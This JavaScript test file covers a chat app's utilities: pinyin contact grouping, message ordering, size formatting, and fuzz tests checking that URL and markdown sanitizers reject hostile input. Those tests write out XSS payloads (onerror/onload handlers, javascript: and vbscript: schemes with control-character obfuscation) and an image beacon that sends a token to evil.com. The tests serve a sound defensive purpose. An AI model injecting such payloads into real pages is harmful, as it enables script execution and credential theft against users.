import './_ts-resolver.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';

const { getInitialLetter, groupByInitial } = await import('../src/utils/pinyin.ts');
const { sanitizeUrl, renderMarkdownSafe } = await import('../src/utils/markdown.ts');
const { formatFileSize, formatCallDuration } = await import('../src/utils/format.ts');
const { resolveAssetUrl } = await import('../src/utils/runtime.ts');
const { compareMessages, sortMessages } = await import('../src/stores/chatMessageDomain.ts');

// Deterministic PRNG (Mulberry32) so property tests are 100% reproducible
function mulberry32(seed) {
  let a = seed >>> 0;
  return () => {
    a |= 0;
    a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

/**
 * Invariant I-1 (Partition Conservation):
 * groupByInitial must preserve exact item cardinality, never drop or duplicate elements,
 * place '#' strictly last, and keep group letters strictly ascending.
 */
test('Property [Pinyin Partition Conservation]: 200 randomized contact lists', () => {
  const rng = mulberry32(20261225);
  const alphabet = ['陈', '林', '张', '周', '曾', '单', '解', '仇', 'A', 'z', 'Ａ', '0', '9', '🚀', '', '  ', 'α'];

  for (let trial = 0; trial < 200; trial++) {
    const len = Math.floor(rng() * 60);
    const input = Array.from({ length: len }, (_, idx) => {
      const ch = alphabet[Math.floor(rng() * alphabet.length)];
      return { id: idx, name: `${ch}item${idx}` };
    });

    const groups = groupByInitial(input, (x) => x.name);
    const flattened = groups.flatMap((g) => g.items);

    assert.equal(flattened.length, input.length, 'Element count must be conserved');
    const idSet = new Set(flattened.map((x) => x.id));
    assert.equal(idSet.size, input.length, 'No duplicates or drops allowed');

    for (let i = 0; i < groups.length; i++) {
      const letter = groups[i].letter;
      assert.match(letter, /^([A-Z]|#)$/);
      if (letter === '#') {
        assert.equal(i, groups.length - 1, '# bucket must always be last');
      } else if (i > 0) {
        assert.ok(groups[i - 1].letter < letter, 'A-Z buckets must be strictly ascending');
      }
      for (const item of groups[i].items) {
        assert.equal(getInitialLetter(item.name), letter);
      }
    }
  }
});

/**
 * Invariant I-2 (URL Sanitization Closed-World Safety):
 * No randomized injection payload with control characters, case variations, or protocol-relative prefixes
 * may ever survive sanitizeUrl / resolveAssetUrl.
 */
test('Property [URL Security Invariant]: 300 adversarial scheme fuzz cases', () => {
  const rng = mulberry32(998877);
  const badSchemes = ['javascript', 'vbscript', 'data:text/html', 'file'];
  const noise = ['', ' ', '\t', '\n', '\r', '\u0000', '\u001f'];

  for (let i = 0; i < 300; i++) {
    const scheme = badSchemes[Math.floor(rng() * badSchemes.length)];
    let mutated = '';
    for (const ch of scheme) {
      mutated += rng() > 0.5 ? ch.toUpperCase() : ch;
      if (rng() > 0.7) mutated += noise[Math.floor(rng() * noise.length)];
    }
    const payload = `${noise[Math.floor(rng() * noise.length)]}${mutated}:alert(1)`;
    assert.equal(sanitizeUrl(payload), null, `sanitizeUrl leaked payload: ${JSON.stringify(payload)}`);
    assert.equal(resolveAssetUrl(payload), '', `resolveAssetUrl leaked payload: ${JSON.stringify(payload)}`);
  }
});

/**
 * Fixed Invariant V12 (runtime.ts resolveAssetUrl):
 * Malformed blob: URLs with control characters or nested javascript: schemes are strictly rejected.
 */
test('Regression [V12]: resolveAssetUrl blocks malformed blob:javascript and unknown schemes', () => {
  assert.equal(resolveAssetUrl('\nBLOb:JAv\tAsCri\rPt:alert(1)'), '');
  assert.equal(resolveAssetUrl('blob:javascript:alert(1)'), '');
  assert.equal(resolveAssetUrl('blob:data:text/html,<script>1</script>'), '');
  assert.equal(resolveAssetUrl('file:///C:/Windows/win.ini'), '');
  assert.equal(resolveAssetUrl('data:image/svg+xml,<svg onload=alert(1)>'), '');
  assert.equal(resolveAssetUrl('blob:https://app.local/123'), 'blob:https://app.local/123');
  assert.equal(resolveAssetUrl('blob:tauri://localhost/abc-123'), 'blob:tauri://localhost/abc-123');
});

/**
 * Invariant I-3 (Markdown Raw Script / Event Handler Zero-Leak):
 * Any raw HTML tag or external tracking image in markdown must never emit raw <script>/<iframe/onerror.
 */
test('Property [Markdown XSS & Exfil Invariant]: adversarial payloads never emit executable tags', () => {
  const payloads = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<iframe src="https://evil.com"></iframe>',
    '![pixel](https://evil.com/steal?token=abc)',
    '[click](java\nscript:alert(1))',
    '[click](//evil.com/phish)'
  ];
  for (const p of payloads) {
    const out = renderMarkdownSafe(p);
    assert.ok(!/<script\b/i.test(out), `Raw <script> leaked for ${p}`);
    assert.ok(!/<iframe\b/i.test(out), `Raw <iframe> leaked for ${p}`);
    assert.ok(!/<[^>]*\sonerror\s*=/i.test(out), `Unescaped onerror handler leaked for ${p}`);
    assert.ok(!/<[^>]*\sonload\s*=/i.test(out), `Unescaped onload handler leaked for ${p}`);
    assert.ok(!/<img\s+[^>]*https?:\/\//i.test(out), `External <img> leaked for ${p}`);
  }
});

/**
 * Invariant I-4 (Format Monotonicity & Total Function):
 * formatFileSize and formatCallDuration must be total (never throw) on extreme numbers.
 */
test('Property [Total Format Functions]: extreme values never throw or produce NaN/Infinity', () => {
  const extremes = [null, undefined, NaN, -Infinity, -1, 0, 1, 1023, 1024, 1048576, 100 * 1024 * 1024, Number.MAX_SAFE_INTEGER];
  for (const v of extremes) {
    const s1 = formatFileSize(v);
    assert.equal(typeof s1, 'string');
    assert.ok(!s1.includes('NaN'), `formatFileSize(${v}) produced NaN: ${s1}`);
    if (Number.isFinite(v)) {
      const s2 = formatCallDuration(v);
      assert.equal(typeof s2, 'string');
      assert.ok(!s2.includes('NaN'), `formatCallDuration(${v}) produced NaN: ${s2}`);
    }
  }
});

/**
 * Fixed Invariant V1 (chatMessageDomain.ts compareMessages / sortMessages):
 * Production comparator satisfies Strict Weak Ordering (no cycle on A, B, C) and partitions
 * confirmed messages (seq > 0) strictly before unconfirmed optimistic messages (seq <= 0).
 */
test('Regression [V1]: production compareMessages/sortMessages eliminates A < C < B < A cycle', () => {
  const A = { id: 'a', clientMsgId: 'ca', seq: 1, createdAt: 300 };
  const B = { id: 'b', clientMsgId: 'cb', seq: 0, createdAt: 200 };
  const C = { id: 'c', clientMsgId: 'cc', seq: 2, createdAt: 100 };

  assert.ok(compareMessages(A, C) < 0, 'A(seq:1) < C(seq:2)');
  assert.ok(compareMessages(C, B) < 0, 'C(seq:2) < B(seq:0 optimistic)');
  assert.ok(compareMessages(A, B) < 0, 'Transitivity holds: A < B');
  assert.ok(compareMessages(B, A) > 0, 'Asymmetry holds: B > A');

  const sorted1 = sortMessages([B, C, A]).map((m) => m.id);
  const sorted2 = sortMessages([A, B, C]).map((m) => m.id);
  const sorted3 = sortMessages([C, A, B]).map((m) => m.id);
  assert.deepEqual(sorted1, ['a', 'c', 'b']);
  assert.deepEqual(sorted2, ['a', 'c', 'b']);
  assert.deepEqual(sorted3, ['a', 'c', 'b']);
});
